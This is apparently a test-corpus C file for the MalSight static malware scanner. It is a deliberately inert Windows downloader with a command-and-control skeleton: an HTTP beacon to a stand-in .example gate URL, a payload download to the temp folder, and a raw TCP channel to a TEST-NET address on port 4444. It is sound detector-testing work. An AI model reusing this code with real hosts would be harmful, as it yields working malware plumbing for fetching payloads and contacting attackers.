/* MalSight static test corpus - downloader / C2 capability.
 *
 * INERT. `armed` is volatile and always 0. Every address is reserved for
 * documentation and testing: the .example TLD (RFC 2606) and 198.51.100.0/24
 * (TEST-NET-2, RFC 5737), so nothing here could reach a real host.
 * Expected findings: HTTP via WinINet, URL download to file (T1105), raw TCP
 * socket send/receive, a hard-coded User-Agent; indicators: the URLs,
 * the domain and the address.
 */
#include <winsock2.h>
#include <windows.h>
#include <wininet.h>
#include <urlmon.h>
#include <stdio.h>

static volatile int armed = 0;

static const char USER_AGENT[] = "Mozilla/5.0 (Windows NT 10.0; MalSightTest) Agent/1.0";
static const char GATE_URL[] = "http://update.malsight-c2.example/gate.php?id=";
static const char PAYLOAD_URL[] = "http://198.51.100.23/payload.bin";

static void beacon(void)
{
    char buffer[512];
    DWORD got = 0;
    HINTERNET session = InternetOpenA(USER_AGENT, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!session)
        return;
    HINTERNET url = InternetOpenUrlA(session, GATE_URL, NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (url) {
        while (InternetReadFile(url, buffer, sizeof buffer, &got) && got)
            fwrite(buffer, 1, got, stdout);
        InternetCloseHandle(url);
    }
    InternetCloseHandle(session);
}

static void download(void)
{
    char path[MAX_PATH];
    GetTempPathA(sizeof path, path);
    lstrcatA(path, "payload.bin");
    URLDownloadToFileA(NULL, PAYLOAD_URL, path, 0, NULL);
}

static void raw_channel(void)
{
    WSADATA wsa;
    struct sockaddr_in peer = { 0 };
    char reply[256];
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        return;
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    peer.sin_family = AF_INET;
    peer.sin_port = htons(4444);
    peer.sin_addr.s_addr = inet_addr("198.51.100.23");
    if (connect(sock, (struct sockaddr *)&peer, sizeof peer) == 0) {
        send(sock, "HELLO", 5, 0);
        recv(sock, reply, sizeof reply, 0);
    }
    closesocket(sock);
    WSACleanup();
}

int main(void)
{
    if (armed == 0x4D53) {
        beacon();
        download();
        raw_channel();
    }
    puts("MalSight static test file (downloader / C2 capability). Inert.");
    return 0;
}
